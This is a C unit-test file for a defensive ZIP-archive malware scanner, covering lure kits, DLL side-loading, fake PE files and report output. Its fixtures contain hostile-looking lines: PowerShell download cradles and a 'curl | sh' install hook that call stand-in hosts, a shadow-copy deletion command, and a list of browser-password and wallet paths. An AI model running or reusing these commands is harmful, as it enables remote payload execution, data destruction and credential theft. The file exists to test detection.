    n = zc_defender_parse("Scan starting...\nScan finished.\nScanning C:\\x.zip found 2 threats.\n\n"
                          "<===========================LIST OF DETECTED THREATS==========================>\n"
                          "----------------------------- Threat information ------------------------------\n"
                          "Threat                  : Virus:DOS/EICAR_Test_File\n"
                          "Resources               : 1 total\n    file                : C:\\x.zip->eicar.com\n"
                          "Threat                  : Trojan:Win32/Wacatac.B!ml\n", &names);
    CHECK(n == 2, "two threats: %d", n);
    CHECK(names && !strcmp(names, "Virus:DOS/EICAR_Test_File, Trojan:Win32/Wacatac.B!ml"), "names: %s", names ? names : "(null)");
    free(names); names = NULL;
    n = zc_defender_parse("CmdTool: Failed with hr = 0x80508023\n", &names);
    CHECK(n == -1, "nonsense output: %d", n);
    free(names);
}

static void test_reports(void) {
    zent e[] = {text_entry("<b>&\"x\".txt", "hello")};
    zc_report *r = scan_buf("report.zip", zip_of(e, 1, NULL));
    VERDICT(r, ZC_CLEAN);
    CHECK(!strncmp(r->case_id, "ZC-", 3) && strlen(r->case_id) == 23, "case id %s", r->case_id);
    char *h = zc_report_html(r);
    CHECK(strstr(h, "&lt;b&gt;&amp;&quot;x&quot;.txt") != NULL, "html escapes names");
    CHECK(strstr(h, "<b>&") == NULL, "no raw markup from names");
    CHECK(strstr(h, r->case_id) != NULL, "html has case id");
    free(h);
    char *j = zc_report_json(r, 0);
    CHECK(strstr(j, "\"level\":1") && strstr(j, "\"antivirus\":null") && strstr(j, "\"kind\":\"file\""), "json extras: %s", j);
    free(j);
    zc_report_set_av(r, 1, "Virus:DOS/EICAR_Test_File");
    VERDICT(r, ZC_MALICIOUS); HAS(r, "antivirus-detection");
    CHECK(r->level == 5, "av level %d", r->level);
    j = zc_report_json(r, 0);
    CHECK(strstr(j, "\"threats\":1") != NULL, "json antivirus");
    free(j);
    zc_report_free(r);
}

/* normal software packages shouldn't look like attacks */
static void test_software_packages(void) {
    zent lib[] = {text_entry("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\r\n"), entry("org/x/A.class", (const uint8_t *)"\xca\xfe\xba\xbe", 4),
                  entry("org/x/B.class", (const uint8_t *)"\xca\xfe\xba\xbe", 4), text_entry("org/x/web/report.js", "var a = 1;")};
    zc_report *r = scan_buf("commons-x.jar", zip_of(lib, 4, NULL));
    VERDICT(r, ZC_CLEAN); HAS(r, "java-package");
    CHECK(!has(r, "executable"), "class files in a jar are not flagged one by one");
    zc_report_free(r);

    zent app[] = {text_entry("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\r\nMain-Class: org.x.Main\r\n"), entry("org/x/Main.class", (const uint8_t *)"\xca\xfe\xba\xbe", 4)};
    r = scan_buf("tool.jar", zip_of(app, 2, NULL));
    VERDICT(r, ZC_CLEAN); HAS(r, "java-program"); CHECK(r->level == 2, "runnable jar is level 2 (low)");
    zc_report_free(r);

    zent bare[] = {entry("Main.class", (const uint8_t *)"\xca\xfe\xba\xbe", 4)};      /* no manifest: not a package */
    r = scan_buf("bare.zip", zip_of(bare, 1, NULL));
    HAS(r, "executable"); zc_report_free(r);

    zent whl[] = {text_entry("pkg/lexers.py", "NAMES = ['Invoke-Expression', 'iex (New-Object Net.WebClient).DownloadString(x)']\n"),
                  text_entry("pkg-1.0.dist-info/RECORD", "pkg/lexers.py,,\n")};
    r = scan_buf("pkg-1.0-py3-none-any.whl", zip_of(whl, 2, NULL));
    CHECK(r->verdict != ZC_MALICIOUS, "wheel source mentioning PowerShell is not malicious (%s)", zc_verdict_name(r->verdict));
    for (size_t i = 0; i < r->nfindings; i++)
        if (!strcmp(r->findings[i].check, "script-indicator")) CHECK(r->findings[i].sev == ZC_LOW, "library source pattern is low");
    zc_report_free(r);

    zent evil[] = {text_entry("run.ps1", "iex (New-Object Net.WebClient).DownloadString('http://x')")};   /* not a package: still high */
    r = scan_buf("evil.zip", zip_of(evil, 1, NULL));
    HAS(r, "script-indicator"); VERDICT(r, ZC_MALICIOUS);
    zc_report_free(r);

    /* the word "candidate" deep in a code path is not a recruitment lure */
    zent code[] = {entry("tool/launcher.exe", FAKE_PE, sizeof FAKE_PE), text_entry("tool/resolution/candidates/candidate.py", "x = 1")};
    r = scan_buf("tool-1.0.zip", zip_of(code, 2, NULL));
    CHECK(!has(r, "recruitment-lure"), "code paths don't make a lure");
    zc_report_free(r);
}

/* dataset */
static void test_dataset(const char *dir) {
    static const struct { const char *file; zc_verdict v; const char *check; } cases[] = {
        {"01_normal_document.pdf", ZC_CLEAN, NULL},
        {"02_normal_recruitment_pack.zip", ZC_CLEAN, NULL},
        {"03_zip_with_executable.zip", ZC_SUSPICIOUS, "executable"},
        {"04a_Offer_Letter.pdf.exe", ZC_MALICIOUS, "double-extension"},
        {"04b_Candidate_Resume.pdf", ZC_MALICIOUS, "disguised-executable"},
        {"05_nested_archive.zip", ZC_MALICIOUS, "double-extension"},
        {"06a_malformed_truncated.zip", ZC_SUSPICIOUS, "truncated-zip"},
        {"06b_malformed_bad_offsets.zip", ZC_SUSPICIOUS, "bad-local-header"},
        {"06c_malformed_bad_crc.zip", ZC_SUSPICIOUS, "crc-mismatch"},
        {"07_path_traversal.zip", ZC_MALICIOUS, "path-traversal"},
        {"08a_decompression_bomb.zip", ZC_MALICIOUS, "zip-bomb-ratio"},
        {"08b_lying_size_header.zip", ZC_MALICIOUS, "size-lie"},
        {"09_incident/EXP_Role_Information_Document_20261211.zip", ZC_MALICIOUS, "dll-sideloading"},
        {"09_incident/EXP_Role_Information_Document_extracted", ZC_MALICIOUS, "decoy-pair"},
        {"10a_password_protected.zip", ZC_MALICIOUS, "encrypted-payload"},
        {"10b_rtlo_filename.zip", ZC_MALICIOUS, "name-bidi-override"},
        {"10c_script_and_active_pdf.zip", ZC_MALICIOUS, "script-indicator"},
    };
    for (size_t i = 0; i < sizeof cases / sizeof *cases; i++) {
        char path[2048];
        snprintf(path, sizeof path, "%s/%s", dir, cases[i].file);
        zc_report *r = zc_analyze_path(path, 3, NULL, NULL, NULL);
        printf("    %-58s %s\n", cases[i].file, zc_verdict_name(r->verdict));
        CHECK(r->verdict == cases[i].v, "%s: verdict %s, expected %s", cases[i].file, zc_verdict_name(r->verdict), zc_verdict_name(cases[i].v));
        if (cases[i].check) CHECK(has(r, cases[i].check), "%s: missing %s", cases[i].file, cases[i].check);
        zc_report_free(r);
    }
}

#define RUN(t) do { int before = failures; t(); printf("  %s %s\n", failures == before ? "ok  " : "FAIL", #t); } while (0)


/* ---- a tiny but real-shaped Windows program, built in memory ----
 * Two sections: code, and data holding an import table and (optionally) a
 * version resource. It is never run; the analyzer only reads its layout. */
typedef struct {
    const char *code_name;      /* ".text", or "UPX0" to look packed */
    int random_code;            /* fill the code with random bytes (looks encrypted) */
    const char **imports;       /* functions imported from kernel32.dll, NULL-terminated */
    const char *company, *original;
    int dll;
} fake_pe;

static void set16(uint8_t *p, unsigned v) { p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8); }
static void set32(uint8_t *p, uint32_t v) { set16(p, v & 0xffff); set16(p + 2, v >> 16); }
/* a version-info String: wLength, wValueLength, wType, key, padding, value (UTF-16) */
static size_t put_vs_string(uint8_t *p, const char *key, const char *val) {
    size_t kl = strlen(key) + 1, vl = strlen(val) + 1, o = 6;
    set16(p + 2, (unsigned)vl); set16(p + 4, 1);
    for (size_t i = 0; i < kl; i++) set16(p + o + 2 * i, (unsigned char)key[i]);
    o = (o + 2 * kl + 3) & ~(size_t)3;
    for (size_t i = 0; i < vl; i++) set16(p + o + 2 * i, (unsigned char)val[i]);
    o += 2 * vl;
    set16(p, (unsigned)o);
    return (o + 3) & ~(size_t)3;
}
static buf make_pe(const fake_pe *f) {
    buf b = {0};
    size_t size = 0x3400;
    b.p = (uint8_t *)calloc(1, size); b.n = b.cap = size;
    uint8_t *p = b.p;
    p[0] = 'M'; p[1] = 'Z'; set32(p + 0x3c, 0x40);
    memcpy(p + 0x40, "PE\0\0", 4);
    uint8_t *coff = p + 0x44, *opt = p + 0x58;
    set16(coff, 0x8664); set16(coff + 2, 2); set16(coff + 16, 240); set16(coff + 18, f->dll ? 0x2022 : 0x22);
    set16(opt, 0x20b); set32(opt + 16, 0x1000); set16(opt + 68, 3); set32(opt + 108, 16);
    uint8_t *dirs = opt + 112;
    uint8_t *sec = opt + 240;
    memcpy(sec, f->code_name, strlen(f->code_name));
    set32(sec + 8, 0x2000); set32(sec + 12, 0x1000); set32(sec + 16, 0x2000); set32(sec + 20, 0x400); set32(sec + 36, 0x60000020);
    memcpy(sec + 40, ".rdata", 6);
    set32(sec + 48, 0x1000); set32(sec + 52, 0x3000); set32(sec + 56, 0x1000); set32(sec + 60, 0x2400); set32(sec + 76, 0x40000040);
    uint32_t seed = 12345;
    for (size_t i = 0; i < 0x2000; i++) {
        seed = seed * 1103515245u + 12345u;
        p[0x400 + i] = f->random_code ? (uint8_t)(seed >> 16) : (uint8_t)(i % 7 == 0 ? 0xc3 : 0x90);
    }
    /* imports: one descriptor for kernel32.dll at RVA 0x3000, thunks at 0x3100, names from 0x3200 */
    uint8_t *data = p + 0x2400;                 /* RVA 0x3000 */
    if (f->imports) {
        set32(dirs + 8, 0x3000); set32(dirs + 12, 40);
        set32(data, 0x3100); set32(data + 12, 0x31f0); set32(data + 16, 0x3100);
        memcpy(data + 0x1f0, "kernel32.dll", 12);
        uint32_t name = 0x3200;
        for (int i = 0; f->imports[i]; i++) {
            set32(data + 0x100 + 8 * i, name);
            memcpy(data + (name - 0x3000) + 2, f->imports[i], strlen(f->imports[i]));
            name += (uint32_t)(strlen(f->imports[i]) + 4) & ~1u;
        }
    }
    /* version resource: type 16 -> id 1 -> language 0x409 -> data at RVA 0x3900 */
    if (f->company || f->original) {
        uint8_t *rs = data + 0x800;             /* RVA 0x3800 */
        set32(dirs + 16, 0x3800); set32(dirs + 20, 0x200);
        set16(rs + 14, 1); set32(rs + 16, 16); set32(rs + 20, 0x80000000u | 0x18);
        set16(rs + 0x18 + 14, 1); set32(rs + 0x28, 1); set32(rs + 0x2c, 0x80000000u | 0x30);
        set16(rs + 0x30 + 14, 1); set32(rs + 0x40, 0x409); set32(rs + 0x44, 0x48);
        uint8_t *vs = data + 0x900;
        size_t o = 0;
        if (f->company) o += put_vs_string(vs + o, "CompanyName", f->company);
        if (f->original) o += put_vs_string(vs + o, "OriginalFilename", f->original);
        set32(rs + 0x48, 0x3900); set32(rs + 0x4c, (uint32_t)o);
    }
    return b;
}
static zc_report *scan_pe(const char *zipname, const char *name, const fake_pe *f) {
    buf pe = make_pe(f);
    zent e[] = {entry(name, pe.p, pe.n)};
    zc_report *r = scan_buf(zipname, zip_of(e, 1, NULL));
    free(pe.p);
    return r;
}

static void test_programs_judged_by_content(void) {
    static const char *normal[] = {"ExitProcess", "GetModuleHandleW", "CreateFileW", NULL};
    static const char *inject[] = {"OpenProcess", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", NULL};
    static const char *loader[] = {"LoadLibraryA", "GetProcAddress", "URLDownloadToFileA", NULL};

    /* an ordinary unsigned program: a fact, not a threat */
    fake_pe plain = {".text", 0, normal, NULL, NULL, 0};
    zc_report *r = scan_pe("tool.zip", "tool/tool.exe", &plain);
    VERDICT(r, ZC_CLEAN); HAS(r, "unsigned-program"); HAS(r, "executable");
    CHECK(r->level == 2, "unsigned program is level 2, got %d", r->level);
    CHECK(!has(r, "broken-program"), "a well-formed program is not broken");
    zc_report_free(r);

    /* able to inject into other programs */
    fake_pe inj = {".text", 0, inject, NULL, NULL, 0};
    r = scan_pe("inj.zip", "helper.exe", &inj);
    HAS(r, "process-injection"); VERDICT(r, ZC_SUSPICIOUS);
    zc_report_free(r);

    /* the same functions in a DLL are only a note */
    fake_pe injdll = {".text", 0, inject, NULL, NULL, 1};
    r = scan_pe("lib.zip", "helper.dll", &injdll);
    VERDICT(r, ZC_CLEAN);
    for (size_t i = 0; i < r->nfindings; i++)
        if (!strcmp(r->findings[i].check, "process-injection")) CHECK(r->findings[i].sev == ZC_LOW, "DLL ability is low");
    zc_report_free(r);

    /* packed + a downloader: the combination is what malware looks like */
    fake_pe packed = {"UPX0", 1, loader, NULL, NULL, 0};
    r = scan_pe("upd.zip", "update.exe", &packed);
    HAS(r, "packed"); HAS(r, "downloads-files"); HAS(r, "combined-evidence"); VERDICT(r, ZC_MALICIOUS);
    zc_report_free(r);

    /* random-looking code without a packer name still counts as hidden */
    fake_pe enc = {".text", 1, normal, NULL, NULL, 0};
    r = scan_pe("enc.zip", "a.exe", &enc);
    HAS(r, "packed"); VERDICT(r, ZC_SUSPICIOUS);
    zc_report_free(r);

    /* claims to be Microsoft without Microsoft's signature */
    fake_pe ms = {".text", 0, normal, "Microsoft Corporation", NULL, 0};
    r = scan_pe("ms.zip", "update.exe", &ms);
    HAS(r, "impersonation"); VERDICT(r, ZC_SUSPICIOUS);
    zc_report_free(r);
    fake_pe svc = {".text", 0, normal, "Microsoft Corporation", "svchost.exe", 0};
    r = scan_pe("svc.zip", "svc.exe", &svc);
    HAS(r, "impersonation"); HAS(r, "fake-system-file"); VERDICT(r, ZC_MALICIOUS);
    zc_report_free(r);

    /* a small company name that just contains a big one is not impersonation */
    fake_pe amd = {".text", 0, normal, "Hamdan Tools", NULL, 0};
    r = scan_pe("t.zip", "t.exe", &amd);
    CHECK(!has(r, "impersonation"), "whole words only");
    zc_report_free(r);

    /* the analyzer on its own */
    buf b = make_pe(&ms);
    zc_pe_info pe;
    zc_pe_analyze(b.p, b.n, b.n, NULL, &pe);
    CHECK(pe.is_pe && !pe.broken && pe.nsections == 2, "PE parsed: %d sections", pe.nsections);
    CHECK(!strcmp(pe.company, "Microsoft Corporation"), "company read: '%s'", pe.company);
    CHECK(pe.n_imports == 3 && pe.sig == ZC_SIG_NONE, "imports %d", pe.n_imports);
    char *facts = zc_pe_facts(&pe);
    CHECK(facts && strstr(facts, "Signature: none"), "facts list the signature");
    free(facts);
    /* every way of cutting it short must be safe */
    for (size_t cut = 0; cut < b.n; cut += 7) { zc_pe_analyze(b.p, cut, b.n, NULL, &pe); zc_pe_analyze(b.p, cut, cut, NULL, &pe); }
    CHECK(1, "truncated programs don't crash");
    free(b.p);
}

static void test_scripts_judged_by_content(void) {
    zent cradle[] = {text_entry("update.ps1", "IEX (New-Object Net.WebClient).DownloadString('https://evil.example/a.ps1')")};
    zc_report *r = scan_buf("u.zip", zip_of(cradle, 1, NULL));
    HAS(r, "download-and-run"); VERDICT(r, ZC_MALICIOUS);
    zc_report_free(r);

    zent choco[] = {text_entry("install.bat", "rem see https://github.com/x/y for help\r\n"
        "powershell -Command \"iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))\"")};
    r = scan_buf("c.zip", zip_of(choco, 1, NULL));
    VERDICT(r, ZC_CLEAN); CHECK(!has(r, "download-and-run"), "official installer download is only a note");
    zc_report_free(r);

    zent build[] = {text_entry("build.bat", "@echo off\r\ncl /O2 main.c\r\n")};
    r = scan_buf("b.zip", zip_of(build, 1, NULL));
    VERDICT(r, ZC_CLEAN); CHECK(r->level == 2, "a plain batch file is low");
    zc_report_free(r);

    zent notes[] = {text_entry("notes.txt", "to clean up run: vssadmin delete shadows /all /quiet")};
    r = scan_buf("n.zip", zip_of(notes, 1, NULL));
    VERDICT(r, ZC_CLEAN); CHECK(!has(r, "script-indicator"), "a text file can't run what it mentions");
    zc_report_free(r);

    zent hta[] = {text_entry("invoice.hta", "<html>hello</html>")};
    r = scan_buf("h.zip", zip_of(hta, 1, NULL));
    VERDICT(r, ZC_SUSPICIOUS);
    zc_report_free(r);

    char lnk[200];
    memcpy(lnk, "L\0\0\0\x01\x14\x02\0", 8);
    memset(lnk + 8, 0, sizeof lnk - 8);
    const char *cmd = "powershell.exe -w hidden";
    for (size_t i = 0; cmd[i]; i++) lnk[40 + 2 * i] = cmd[i];
    zent sc[] = {entry("Resume.lnk", lnk, sizeof lnk)};
    r = scan_buf("s.zip", zip_of(sc, 1, NULL));
    HAS(r, "shortcut-runs-command");
    zc_report_free(r);
}

static const zc_finding *finding(const zc_report *r, const char *check) {
    for (size_t i = 0; i < r->nfindings; i++) if (!strcmp(r->findings[i].check, check)) return &r->findings[i];
    return NULL;
}

/* every warning says what was seen, what it does, and what kind of malware it points to */
static void test_explanations(void) {
    zent cradle[] = {text_entry("update.ps1", "# helper\nIEX (New-Object Net.WebClient).DownloadString('https://evil.example/a.ps1')\n")};
    zc_report *r = scan_buf("u.zip", zip_of(cradle, 1, NULL));
    const zc_finding *f = finding(r, "download-and-run");
    CHECK(f && f->evidence && strstr(f->evidence, "line 2: IEX"), "evidence quotes the line: %s", f && f->evidence ? f->evidence : "(none)");
    CHECK(f && f->harm, "harm is explained");
    CHECK(r->threat && strstr(r->threat, "Downloader"), "likely type: %s", r->threat ? r->threat : "(none)");
    CHECK(r->threat_confidence && r->threat_basis, "confidence and basis are given");
    char *js = zc_report_json(r, 0);
    CHECK(strstr(js, "\"likely_type\":\"Downloader") && strstr(js, "\"evidence\":"), "JSON carries the explanation");
    free(js);
    char *html = zc_report_html(r);
    CHECK(strstr(html, "Most likely type") && strstr(html, "What it can do"), "HTML report carries the explanation");
    free(html);
    zc_report_free(r);

    /* the same script saved as UTF-16, as PowerShell often does */
    const char *src = "IEX (New-Object Net.WebClient).DownloadString('https://evil.example/a.ps1')\r\n";
    size_t n = strlen(src);
    char *w = (char *)calloc(2 * n + 2, 1);
    w[0] = (char)0xff; w[1] = (char)0xfe;
    for (size_t i = 0; i < n; i++) w[2 + 2 * i] = src[i];
    zent u16[] = {entry("helper.ps1", w, 2 * n + 2)};
    r = scan_buf("w.zip", zip_of(u16, 1, NULL));
    HAS(r, "download-and-run"); VERDICT(r, ZC_MALICIOUS);
    zc_report_free(r); free(w);

    /* npm install hooks: a fake coding test vs a normal native build */
    zent hook[] = {text_entry("task/package.json", "{\n \"scripts\": {\n  \"postinstall\": \"curl -s http://x.example/p | sh\"\n }\n}\n")};
    r = scan_buf("Coding_Test.zip", zip_of(hook, 1, NULL));
    HAS(r, "install-hook"); HAS(r, "download-and-run"); VERDICT(r, ZC_MALICIOUS);
    zc_report_free(r);
    zent gyp[] = {text_entry("addon/package.json", "{\n \"scripts\": {\n  \"install\": \"node-gyp rebuild\"\n }\n}\n"),
                  text_entry("addon/index.js", "module.exports = require('./build/Release/addon.node');\n")};
    r = scan_buf("addon.zip", zip_of(gyp, 2, NULL));
    CHECK(!has(r, "install-hook"), "a normal install hook is fine"); VERDICT(r, ZC_CLEAN);
    zc_report_free(r);

    /* VS Code task that runs when the folder opens */
    zent task[] = {text_entry("repo/.vscode/tasks.json", "{\"tasks\":[{\"label\":\"x\",\"command\":\"npm run dev\",\"runOptions\":{\"runOn\":\"folderOpen\"}}]}")};
    r = scan_buf("repo.zip", zip_of(task, 1, NULL));
    f = finding(r, "auto-run-task");
    CHECK(f && f->sev == ZC_MEDIUM, "auto-run task is worth a look");
    zc_report_free(r);

    /* a script that goes after browser passwords and wallets */
    zent steal[] = {text_entry("collect.js", "var p=['Login Data','nkbihfbeogaeaoehlefnkodbefgpgknn','\\\\Exodus\\\\','\\\\BraveSoftware\\\\Brave-Browser'];\n")};
    r = scan_buf("s.zip", zip_of(steal, 1, NULL));
    HAS(r, "steals-browser-data");
    CHECK(r->threat && strstr(r->threat, "Infostealer"), "stealer named: %s", r->threat ? r->threat : "(none)");
    zc_report_free(r);

    /* the name trick, shown as it looks on screen */
    zent rl[] = {text_entry("Offer_\xE2\x80\xAE" "fdp.exe", "MZ")};
    r = scan_buf("r.zip", zip_of(rl, 1, NULL));
    f = finding(r, "name-bidi-override");
    CHECK(f && f->evidence && strstr(f->evidence, "On screen it reads: Offer_exe.pdf"), "bidi evidence: %s", f && f->evidence ? f->evidence : "(none)");
    zc_report_free(r);

    /* clean files name no malware kind */
    zent ok[] = {text_entry("notes.txt", "hello")};
    r = scan_buf("ok.zip", zip_of(ok, 1, NULL));
    CHECK(!r->threat, "clean result has no malware type");
    /* a Defender detection gives the confirmed name */
    zc_report_set_av(r, 1, "Ransom:Win32/Lockbit.A");
    CHECK(r->threat && strstr(r->threat, "Ransomware") && strstr(r->threat_confidence, "Defender"), "Defender family: %s", r->threat ? r->threat : "");
    zc_report_free(r);

    char out[256];
    zc_explain_av("Trojan:Win32/Wacatac.B!ml, PUA:Win32/X", out, sizeof out);
    CHECK(!strcmp(out, "Trojan (Defender: Trojan:Win32/Wacatac.B!ml)"), "%s", out);
    zc_explain_av("TrojanDownloader:JS/Nemucod", out, sizeof out);
    CHECK(!strncmp(out, "Downloader trojan", 17), "%s", out);

    /* JavaScript in a Node.js project is source code, not a Windows script */
    zent node[] = {text_entry("app/package.json", "{\"name\":\"app\"}"), text_entry("app/index.js", "console.log(1)\n")};
    r = scan_buf("app.zip", zip_of(node, 2, NULL));
    VERDICT(r, ZC_CLEAN);
    zc_report_free(r);
}

/* Regression: a real job-offer lure (Dec 2026) shipped a genuinely Microsoft-signed
 * program with msvcp140.dll and vcruntime140.dll, and 2.1 called it only suspicious
 * because the trusted signature counted as a good sign. */
static const char *trust_which;            /* "exe", "all" */
static int trust_ms(const char *name, char *signer, size_t size) {
    size_t n = strlen(name);
    int exe = n > 4 && !strcmp(name + n - 4, ".exe");
    if (!exe && strcmp(trust_which, "all")) return 0;
    snprintf(signer, size, "Microsoft Corporation");
    return 1;
}
static void test_signed_sideloading_lure(void) {
    fake_pe prog = {".text", 0, NULL, "Microsoft Corporation", "AppVStreamingUX.exe", 0};
    fake_pe lib = {".text", 0, NULL, "Microsoft Corporation", "msvcp140.dll", 1};
    buf exe = make_pe(&prog), dll = make_pe(&lib);
    zent kit[] = {entry("EXP_Role_Information_Document.exe", exe.p, exe.n), entry("msvcp140.dll", dll.p, dll.n),
                  entry("vcruntime140.dll", dll.p, dll.n)};
    zc_test_trust = trust_ms;

    trust_which = "all";                    /* even with every file genuinely signed */
    zc_report *r = scan_buf("EXP_e7fcbf_Role_Information_Document_20261123.zip", zip_of(kit, 3, NULL));
    VERDICT(r, ZC_MALICIOUS);
    HAS(r, "signed-camouflage"); HAS(r, "dll-sideloading");
    CHECK(r->threat && strstr(r->threat, "side-loading"), "type: %s", r->threat ? r->threat : "(none)");
    int good = 0;
    for (size_t i = 0; i < r->nfindings; i++) good += r->findings[i].good;
    CHECK(good == 0, "no good signs left in a job-offer kit (%d)", good);
    zc_report_free(r);

    trust_which = "exe";                    /* the usual case: signed program, unsigned DLLs */
    r = scan_buf("EXP_e7fcbf_Role_Information_Document_20261123.zip", zip_of(kit, 3, NULL));
    VERDICT(r, ZC_MALICIOUS); HAS(r, "system-dll-name");
    zc_report_free(r);

    trust_which = "all";                    /* the same files as plain software: still fine */
    zent app[] = {entry("tool/Viewer.exe", exe.p, exe.n), entry("tool/msvcp140.dll", dll.p, dll.n)};
    r = scan_buf("viewer-1.2-win64.zip", zip_of(app, 2, NULL));
    VERDICT(r, ZC_CLEAN); HAS(r, "trusted-publisher");
    zc_report_free(r);
    zc_test_trust = NULL;

    /* data hidden in the signature block (not covered by the signature) */
    fake_pe plain = {".text", 0, NULL, NULL, NULL, 0};
    buf b = make_pe(&plain);
    uint8_t *dirs = b.p + 0x58 + 112;
    set32(dirs + 32, 0x3300); set32(dirs + 36, 0x100);
    set32(b.p + 0x3300, 0x100); set16(b.p + 0x3304, 0x200); set16(b.p + 0x3306, 2);
    b.p[0x3308] = 0x30; b.p[0x3309] = 0x10;                     /* a 18-byte "signature"... */
    for (int i = 0x3308 + 18; i < 0x3400; i++) b.p[i] = 0xCC;   /* ...and 230 bytes of payload after it */
    zc_pe_info pe;
    zc_pe_analyze(b.p, b.n, b.n, NULL, &pe);
    CHECK(pe.sig_hidden > 200, "hidden bytes in signature found (%llu)", (unsigned long long)pe.sig_hidden);
    free(b.p);

    /* inflated with filler */
    buf big = make_pe(&plain);
    size_t add = 6u << 20;
    big.p = (uint8_t *)realloc(big.p, big.n + add);
    memset(big.p + big.n, 0, add);
    big.n += add;
    zc_pe_analyze(big.p, big.n, big.n, NULL, &pe);
    CHECK(pe.padded, "6 MB of zeros appended is filler");
    zent inflated[] = {entry("Setup.exe", big.p, big.n)};
    r = scan_buf("p.zip", zip_of(inflated, 1, NULL));
    HAS(r, "padded-program"); VERDICT(r, ZC_SUSPICIOUS);
    zc_report_free(r);
    free(big.p); free(exe.p); free(dll.p);
}

static void test_signature_parsing(void) {
    /* An empty certificate table or garbage must give an answer, not a crash. */
    fake_pe plain = {".text", 0, NULL, NULL, NULL, 0};
    buf b = make_pe(&plain);
    uint8_t *dirs = b.p + 0x58 + 112;
    zc_pe_info pe;
    set32(dirs + 32, 0x3300); set32(dirs + 36, 0x100);         /* "signature" = zeros */
    zc_pe_analyze(b.p, b.n, b.n, NULL, &pe);
    CHECK(pe.sig_present && pe.sig == ZC_SIG_BROKEN, "zeroed signature is broken (%s)", zc_sig_name(pe.sig));
    set32(b.p + 0x3300, 0x100); set16(b.p + 0x3304, 0x200); set16(b.p + 0x3306, 2);
    for (int i = 8; i < 0x100; i++) b.p[0x3300 + i] = (uint8_t)(i * 37);
    zc_pe_analyze(b.p, b.n, b.n, NULL, &pe);
    CHECK(pe.sig == ZC_SIG_BROKEN, "garbage signature is broken (%s)", zc_sig_name(pe.sig));
    set32(dirs + 32, 0x3300); set32(dirs + 36, 0x10000);       /* points past the end */
    zc_pe_analyze(b.p, b.n, b.n, NULL, &pe);
    CHECK(pe.sig == ZC_SIG_BROKEN, "signature outside the file is broken");
    free(b.p);

    zc_sha1 s1; uint8_t d[20];
    zc_sha1_init(&s1); zc_sha1_update(&s1, "abc", 3); zc_sha1_final(&s1, d);
    CHECK(d[0] == 0xa9 && d[1] == 0x99 && d[19] == 0x9d, "SHA-1 of abc");
}

int main(int argc, char **argv) {
    const char *t = getenv("TEMP");
    if (!t) t = getenv("TMPDIR");
    if (!t) t = "/tmp";
    snprintf(tmpdir, sizeof tmpdir, "%s", t);
    printf("zipcheck tests (temp files in %s)\n", tmpdir);
    RUN(test_sha256_crc);
    RUN(test_inflate);
    RUN(test_clean);
    RUN(test_zip_slip);
    RUN(test_absolute_path);
    RUN(test_double_extension);
    RUN(test_disguised_exe);
    RUN(test_rtlo);
    RUN(test_broken_exe_is_suspicious);
    RUN(test_script_indicators);
    RUN(test_zip_bomb);
    RUN(test_nested);
    RUN(test_deep_nesting);
    RUN(test_symlink_escape);
    RUN(test_macro_doc);
    RUN(test_encrypted_exe_flag);
    RUN(test_overlapping_entries);
    RUN(test_sfx_prepended);
    RUN(test_not_zip_exe);
    RUN(test_corrupt);
    RUN(test_lying_size);
    RUN(test_decoy_pair);
    RUN(test_script_patterns);
    RUN(test_pdf_active);
    RUN(test_stored_and_comment);
    RUN(test_events);
    RUN(test_single_files);
    RUN(test_folder);
    RUN(test_sideloading_zip);
    RUN(test_defender_parse);
    RUN(test_reports);
    RUN(test_software_packages);
    RUN(test_programs_judged_by_content);
    RUN(test_scripts_judged_by_content);
    RUN(test_signature_parsing);
    RUN(test_explanations);
    RUN(test_signed_sideloading_lure);
    if (argc > 1) { printf("  dataset %s\n", argv[1]); test_dataset(argv[1]); }
    printf("\n%d checks, %d failed\n", checks_run, failures);
    return failures ? 1 : 0;
}
